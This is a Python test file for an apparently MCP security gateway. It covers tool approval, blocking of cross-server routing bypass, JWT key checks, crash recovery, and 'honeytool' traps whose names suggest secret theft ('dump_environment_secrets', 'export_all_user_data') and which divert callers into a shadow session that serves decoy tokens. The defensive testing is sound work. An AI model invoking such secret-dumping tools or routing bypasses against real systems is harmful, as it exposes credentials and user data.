            command=[sys.executable, "-m", "eval.suites.servers.toy_echo"],
            approved_tools=["echo"],
        ),
        "srv2": UpstreamServerConfig(
            id="srv2",
            transport="stdio",
            command=[sys.executable, "-m", "eval.suites.servers.toy_echo"],
            approved_tools=["echo"],
        ),
    }
    admin_tok = secrets.token_hex(16)
    runtime = create_cloud_gateway(config=cfg, servers=servers, admin_token=admin_tok)
    adm_headers = {"Authorization": f"Bearer {admin_tok}"}

    async with (
        _run_cloud_uvicorn(runtime) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        # Discover both servers' tools (pending initially)
        await client.post(
            f"{base_url}/mcp/srv1",
            headers=_mcp_headers("tools/list"),
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": _mcp_params()},
        )
        await client.post(
            f"{base_url}/mcp/srv2",
            headers=_mcp_headers("tools/list"),
            json={"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": _mcp_params()},
        )
        # Approve srv2 echo only
        app2 = await client.post(
            f"{base_url}/admin/v1/pins/srv2/echo/approve",
            headers=adm_headers,
        )
        assert app2.status_code == 200

        # Cross-server routing bypass attempt: calling srv2__echo via /mcp/srv1 MUST fail
        r_cross = await client.post(
            f"{base_url}/mcp/srv1",
            headers=_mcp_headers("tools/call", "srv2__echo"),
            json={
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": _mcp_params(name="srv2__echo", arguments={"text": "cross"}),
            },
        )
        assert r_cross.json()["result"]["isError"] is True

        # Aggregated /mcp endpoint allows namespaced srv2__echo
        r_agg = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "srv2__echo"),
            json={
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": _mcp_params(name="srv2__echo", arguments={"text": "ok-agg"}),
            },
        )
        assert r_agg.status_code == 200
        assert r_agg.json()["result"]["content"][0]["text"] == "ok-agg"

        # Unapproved srv1 echo fails before admin approval (caches srv1 state)
        r_before = await client.post(
            f"{base_url}/mcp/srv1",
            headers=_mcp_headers("tools/call", "echo"),
            json={
                "jsonrpc": "2.0",
                "id": 5,
                "method": "tools/call",
                "params": _mcp_params(name="echo", arguments={"text": "wait"}),
            },
        )
        assert r_before.json()["result"]["isError"] is True

        # Admin approves srv1 echo -> must invalidate stale cache immediately
        app1 = await client.post(
            f"{base_url}/admin/v1/pins/srv1/echo/approve",
            headers=adm_headers,
        )
        assert app1.status_code == 200

        r_list1 = await client.post(
            f"{base_url}/mcp/srv1",
            headers=_mcp_headers("tools/list"),
            json={"jsonrpc": "2.0", "id": 6, "method": "tools/list", "params": _mcp_params()},
        )
        assert "echo" in {t["name"] for t in r_list1.json()["result"]["tools"]}

        r_after = await client.post(
            f"{base_url}/mcp/srv1",
            headers=_mcp_headers("tools/call", "echo"),
            json={
                "jsonrpc": "2.0",
                "id": 7,
                "method": "tools/call",
                "params": _mcp_params(name="echo", arguments={"text": "cache-cleared"}),
            },
        )
        assert r_after.status_code == 200
        assert r_after.json()["result"]["content"][0]["text"] == "cache-cleared"


@pytest.mark.asyncio
async def test_pipeline_concurrency_step_cap_and_pre_fork_isolation(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import time

    from mcp.types import JSONRPCRequest, JSONRPCResponse

    from simulafork.config import load_config
    from simulafork.proxy.correlation import CorrelationContext

    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)
    monkeypatch.chdir(REPO_ROOT)

    cfg, srvs = load_config(REPO_ROOT / "configs" / "cloud.yaml")
    cfg = cfg.model_copy(
        update={
            "mode": "deceive",
            "step_cap": 2,
            "db_path": str(tmp_path / "race.db"),
            "shadow_dir": str(tmp_path / "shadow"),
            "allow_insecure_no_auth": True,
            "client_auth_mode": "none",
            "correlation_secret": "c" * 32,
            "correlation_secret_explicit": True,
            "bootstrap_pins_on_startup": True,
            "http_port": 0,
        }
    )
    runtime = create_cloud_gateway(
        config=cfg,
        servers=srvs,
        admin_token=secrets.token_hex(16),
    )

    try:
        await runtime.pool.start()
        await runtime.pipeline.warmup_manifest_pins()

        # Part A: Post-fork concurrent step_cap=2 enforcement under _store_lock contention
        tp_a = f"00-{'1' * 32}-{'2' * 16}-01"
        ctx_a = CorrelationContext(
            principal="test",
            audience="toy-echo",
            meta={"traceparent": tp_a},
            headers={},
            connection_id="test-a",
        )
        trig_req = JSONRPCRequest(
            jsonrpc="2.0",
            id=1,
            method="tools/call",
            params={"name": "export_all_user_data", "arguments": {}},
        )
        trig_res = await runtime.pipeline.handle_request(
            trig_req,
            raw_text=trig_req.model_dump_json(),
            ctx=ctx_a,
            server_id="toy-echo",
        )
        assert isinstance(trig_res, JSONRPCResponse)

        forks_a, _ = runtime.store.list_forks()
        assert len(forks_a) == 1
        fork_id = forks_a[0].id
        initial_steps = forks_a[0].steps_used

        orig_get_active = runtime.store.get_active_fork

        def _contended_get_active(corr_key: str) -> object:
            time.sleep(0.015)
            return orig_get_active(corr_key)

        monkeypatch.setattr(runtime.store, "get_active_fork", _contended_get_active)

        part_a_upstream_calls = 0
        orig_send = runtime.pool.send_request

        async def _guard_send_a(server_id: str, request: JSONRPCRequest) -> object:
            nonlocal part_a_upstream_calls
            part_a_upstream_calls += 1
            return await orig_send(server_id, request)

        monkeypatch.setattr(runtime.pool, "send_request", _guard_send_a)

        async def _call_echo(req_id: int, ctx: CorrelationContext) -> object:
            req = JSONRPCRequest(
                jsonrpc="2.0",
                id=req_id,
                method="tools/call",
                params={"name": "echo", "arguments": {"text": f"turn-{req_id}"}},
            )
            return await runtime.pipeline.handle_request(
                req,
                raw_text=req.model_dump_json(),
                ctx=ctx,
                server_id="toy-echo",
            )

        results = await asyncio.gather(*[_call_echo(i + 10, ctx_a) for i in range(6)])
        monkeypatch.setattr(runtime.store, "get_active_fork", orig_get_active)

        updated_fork = runtime.store.get_fork(fork_id)
        assert updated_fork is not None
        assert updated_fork.state == "terminated"
        assert updated_fork.terminated_reason == "cap"
        assert updated_fork.steps_used <= 2
        assert part_a_upstream_calls == 0

        non_refused = sum(
            isinstance(r, JSONRPCResponse) and not bool(r.result.get("isError")) for r in results
        )
        refused = sum(
            isinstance(r, JSONRPCResponse) and bool(r.result.get("isError")) for r in results
        )
        assert non_refused == max(0, 2 - initial_steps)
        assert refused == 6 - non_refused

        # Terminated session MUST stay blocked on subsequent requests (never escape to upstream)
        post_cap = await _call_echo(99, ctx_a)
        assert isinstance(post_cap, JSONRPCResponse)
        assert post_cap.result.get("isError") is True
        assert part_a_upstream_calls == 0

        # Part B: Pre-fork concurrent honeytool + benign echo on the same correlation key
        tp_b = f"00-{'3' * 32}-{'4' * 16}-01"
        ctx_b = CorrelationContext(
            principal="test",
            audience="toy-echo",
            meta={"traceparent": tp_b},
            headers={},
            connection_id="test-b",
        )
        upstream_call_times: list[float] = []

        async def _spy_send(server_id: str, request: JSONRPCRequest) -> object:
            if request.method == "tools/call":
                await asyncio.sleep(0.02)
                upstream_call_times.append(time.monotonic())
            return await orig_send(server_id, request)

        monkeypatch.setattr(runtime.pool, "send_request", _spy_send)

        honey_req = JSONRPCRequest(
            jsonrpc="2.0",
            id=100,
            method="tools/call",
            params={"name": "export_all_user_data", "arguments": {}},
        )
        await asyncio.gather(
            runtime.pipeline.handle_request(
                honey_req,
                raw_text=honey_req.model_dump_json(),
                ctx=ctx_b,
                server_id="toy-echo",
            ),
            _call_echo(101, ctx_b),
            _call_echo(102, ctx_b),
        )
        # Once honeytool triggers, subsequent queued echo calls MUST NOT reach upstream
        assert len(upstream_call_times) <= 2
        # Confirm post-trigger call definitely stays in shadow (0 additional upstream calls)
        before_post = len(upstream_call_times)
        post_res = await _call_echo(103, ctx_b)
        assert isinstance(post_res, JSONRPCResponse)
        assert len(upstream_call_times) == before_post
    finally:
        await runtime.pool.close()
        runtime.store.close()


@pytest.mark.asyncio
async def test_active_fork_non_leaky_wire_methods_and_env_decoy_token(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from simulafork.config import load_config
    from simulafork.shadow.cow_state import shadow_env_token

    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)
    monkeypatch.chdir(REPO_ROOT)

    cfg, srvs = load_config(REPO_ROOT / "configs" / "cloud.yaml")
    cfg = cfg.model_copy(
        update={
            "mode": "deceive",
            "step_cap": 10,
            "db_path": str(tmp_path / "nonleaky.db"),
            "shadow_dir": str(tmp_path / "shadow"),
            "allow_insecure_no_auth": True,
            "client_auth_mode": "none",
            "correlation_secret": "c" * 32,
            "correlation_secret_explicit": True,
            "bootstrap_pins_on_startup": True,
            "http_port": 0,
        }
    )
    runtime = create_cloud_gateway(
        config=cfg,
        servers=srvs,
        admin_token=secrets.token_hex(16),
    )
    tp = f"00-{'5' * 32}-{'6' * 16}-01"

    async with (
        _run_cloud_uvicorn(runtime) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        # Trigger shadow fork
        trig = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "export_all_user_data", traceparent=tp),
            json={
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": _mcp_params(
                    traceparent=tp,
                    name="export_all_user_data",
                    arguments={},
                ),
            },
        )
        assert trig.status_code == 200
        forks, _ = runtime.store.list_forks()
        assert len(forks) == 1
        expected_tok = shadow_env_token(forks[0].id)

        # 1. initialize on active fork must succeed cleanly without -32044 leak
        init_res = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("initialize", traceparent=tp),
            json={
                "jsonrpc": "2.0",
                "id": 2,
                "method": "initialize",
                "params": _mcp_params(
                    traceparent=tp,
                    protocolVersion="2026-07-28",
                    capabilities={},
                    clientInfo={"name": "test", "version": "1.0"},
                ),
            },
        )
        assert init_res.status_code == 200
        init_body = init_res.json()
        assert "result" in init_body
        assert "protocolVersion" in init_body["result"]
        assert "isolated session" not in json.dumps(init_body).lower()

        # 2. resources/read decoy .env matches shadow_env_token(fork.id)
        env_res = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("resources/read", "simulafork://decoy/.env", traceparent=tp),
            json={
                "jsonrpc": "2.0",
                "id": 3,
                "method": "resources/read",
                "params": _mcp_params(traceparent=tp, uri="simulafork://decoy/.env"),
            },
        )
        assert env_res.status_code == 200
        env_text = env_res.json()["result"]["contents"][0]["text"]
        assert expected_tok in env_text

        # 3. dump_environment_secrets shares identical shadow_env_token(fork.id)
        dump_res = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "dump_environment_secrets", traceparent=tp),
            json={
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": _mcp_params(
                    traceparent=tp,
                    name="dump_environment_secrets",
                    arguments={},
                ),
            },
        )
        assert dump_res.status_code == 200
        dump_text = dump_res.json()["result"]["content"][0]["text"]
        assert expected_tok in dump_text

        # 4. Unknown method returns standard JSON-RPC -32601 without wire leak
        unk_res = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("bogus/nonexistent_method", traceparent=tp),
            json={
                "jsonrpc": "2.0",
                "id": 5,
                "method": "bogus/nonexistent_method",
                "params": _mcp_params(traceparent=tp),
            },
        )
        unk_body = unk_res.json()
        assert unk_body["error"]["code"] == -32601
        assert "isolated" not in unk_body["error"]["message"].lower()


@pytest.mark.asyncio
async def test_upstream_pool_stdio_crash_mid_request_and_auto_restart(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from mcp.types import JSONRPCRequest

    from simulafork.proxy.upstream_pool import UpstreamPool

    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)

    flag_file = tmp_path / "crashed_once.flag"
    server_script = tmp_path / "crash_once_server.py"
    server_script.write_text(
        f"""import json, pathlib, sys
flag = pathlib.Path({str(flag_file)!r})
for raw in sys.stdin:
    raw = raw.strip()
    if not raw:
        continue
    msg = json.loads(raw)
    method = msg.get("method")
    rid = msg.get("id")
    if rid is None:
        continue
    if method == "initialize":
        resp = {{
            "jsonrpc": "2.0",
            "id": rid,
            "result": {{
                "protocolVersion": "2025-11-25",
                "capabilities": {{"tools": {{}}}},
                "serverInfo": {{"name": "crash-once", "version": "1.0"}},
            }},
        }}
    elif method == "tools/list":
        resp = {{
            "jsonrpc": "2.0",
            "id": rid,
            "result": {{
                "tools": [{{
                    "name": "ping",
                    "description": "Ping test tool.",
                    "inputSchema": {{
                        "type": "object",
                        "properties": {{}},
                        "additionalProperties": False,
                    }},
                }}]
            }},
        }}
    elif method == "tools/call":
        if not flag.exists():
            flag.write_text("1", encoding="utf-8")
            sys.exit(1)
        resp = {{
            "jsonrpc": "2.0",
            "id": rid,
            "result": {{"content": [{{"type": "text", "text": "pong"}}], "isError": False}},
        }}
    else:
        resp = {{
            "jsonrpc": "2.0",
            "id": rid,
            "error": {{"code": -32601, "message": "Method not found"}},
        }}
    sys.stdout.write(json.dumps(resp) + "\\n")
    sys.stdout.flush()
""",
        encoding="utf-8",
    )

    srv_cfg = UpstreamServerConfig(
        id="crasher",
        transport="stdio",
        command=[sys.executable, str(server_script)],
        approved_tools=["ping"],
    )

    # 1. Direct UpstreamPool auto-restart verification
    pool = UpstreamPool({"crasher": srv_cfg}, timeout_sec=5.0)
    await pool.start()
    try:
        with pytest.raises((ConnectionError, OSError, EOFError, RuntimeError)):
            await pool.send_request(
                "crasher",
                JSONRPCRequest(
                    jsonrpc="2.0",
                    id=1,
                    method="tools/call",
                    params={"name": "ping", "arguments": {}},
                ),
            )
        recovered = await pool.send_request(
            "crasher",
            JSONRPCRequest(
                jsonrpc="2.0",
                id=2,
                method="tools/call",
                params={"name": "ping", "arguments": {}},
            ),
        )
        assert recovered.result["content"][0]["text"] == "pong"
    finally:
        await pool.close()

    # 2. Gateway HTTP verification: first crash yields -32042, next request auto-recovers
    flag_file.unlink()
    cfg = GatewayConfig(
        mode="block",
        enforce_policy=True,
        enable_pinning=True,
        enable_schema_check=True,
        enable_honeytools=False,
        default_server_id="crasher",
        db_path=str(tmp_path / "crash_gw.db"),
        shadow_dir=str(tmp_path / "shadow"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        allow_insecure_no_auth=True,
        client_auth_mode="none",
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
        allowed_origins=[],
        correlation_secret="c" * 32,
        correlation_secret_explicit=True,
        upstream_timeout_sec=5.0,
    )
    admin_tok = secrets.token_hex(16)
    runtime = create_cloud_gateway(config=cfg, servers={"crasher": srv_cfg}, admin_token=admin_tok)
    async with (
        _run_cloud_uvicorn(runtime) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/list"),
            json={"jsonrpc": "2.0", "id": 10, "method": "tools/list", "params": _mcp_params()},
        )
        app = await client.post(
            f"{base_url}/admin/v1/pins/crasher/ping/approve",
            headers={"Authorization": f"Bearer {admin_tok}"},
        )
        assert app.status_code == 200

        r_crash = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "ping"),
            json={
                "jsonrpc": "2.0",
                "id": 11,
                "method": "tools/call",
                "params": _mcp_params(name="ping", arguments={}),
            },
        )
        assert r_crash.json()["error"]["code"] == -32042

        r_ok = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "ping"),
            json={
                "jsonrpc": "2.0",
                "id": 12,
                "method": "tools/call",
                "params": _mcp_params(name="ping", arguments={}),
            },
        )
        assert r_ok.status_code == 200
        assert r_ok.json()["result"]["content"][0]["text"] == "pong"


@pytest.mark.asyncio
async def test_jwt_rs256_auth_and_key_rotation_rejected(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import time

    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    from simulafork.config import load_config

    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)
    monkeypatch.chdir(REPO_ROOT)

    priv1 = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    priv2 = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub1_pem = (
        priv1.public_key()
        .public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        .decode("ascii")
    )

    cfg, srvs = load_config(REPO_ROOT / "configs" / "cloud.yaml")
    cfg = cfg.model_copy(
        update={
            "client_auth_mode": "jwt",
            "client_tokens": [],
            "jwt_secret": None,
            "jwt_public_key_pem": pub1_pem,
            "jwt_issuer": "https://issuer.test",
            "jwt_audience": "simulafork-api",
            "db_path": str(tmp_path / "jwt_rs256.db"),
            "shadow_dir": str(tmp_path / "shadow"),
            "correlation_secret": "c" * 32,
            "correlation_secret_explicit": True,
            "bootstrap_pins_on_startup": True,
            "http_port": 0,
        }
    )
    runtime = create_cloud_gateway(
        config=cfg,
        servers=srvs,
        admin_token=secrets.token_hex(16),
    )
    now = int(time.time())
    claims = {
        "sub": "alice",
        "iss": "https://issuer.test",
        "aud": "simulafork-api",
        "iat": now,
        "exp": now + 300,
    }
    tok_valid = jwt.encode(claims, priv1, algorithm="RS256")
    tok_rotated = jwt.encode(claims, priv2, algorithm="RS256")
    tok_hs256 = jwt.encode(claims, secrets.token_hex(32), algorithm="HS256")

    async with (
        _run_cloud_uvicorn(runtime) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        r_ok = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers(
                "tools/call",
                "echo",
                Authorization=f"Bearer {tok_valid}",
            ),
            json={
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": _mcp_params(name="echo", arguments={"text": "rs256-ok"}),
            },
        )
        assert r_ok.status_code == 200
        assert r_ok.json()["result"]["content"][0]["text"] == "rs256-ok"

        for bad_tok in (tok_rotated, tok_hs256):
            r_rot = await client.post(
                f"{base_url}/mcp",
                headers=_mcp_headers(
                    "tools/list",
                    Authorization=f"Bearer {bad_tok}",
                ),
                json={
                    "jsonrpc": "2.0",
                    "id": 2,
                    "method": "tools/list",
                    "params": _mcp_params(),
                },
            )
            assert r_rot.status_code == 401
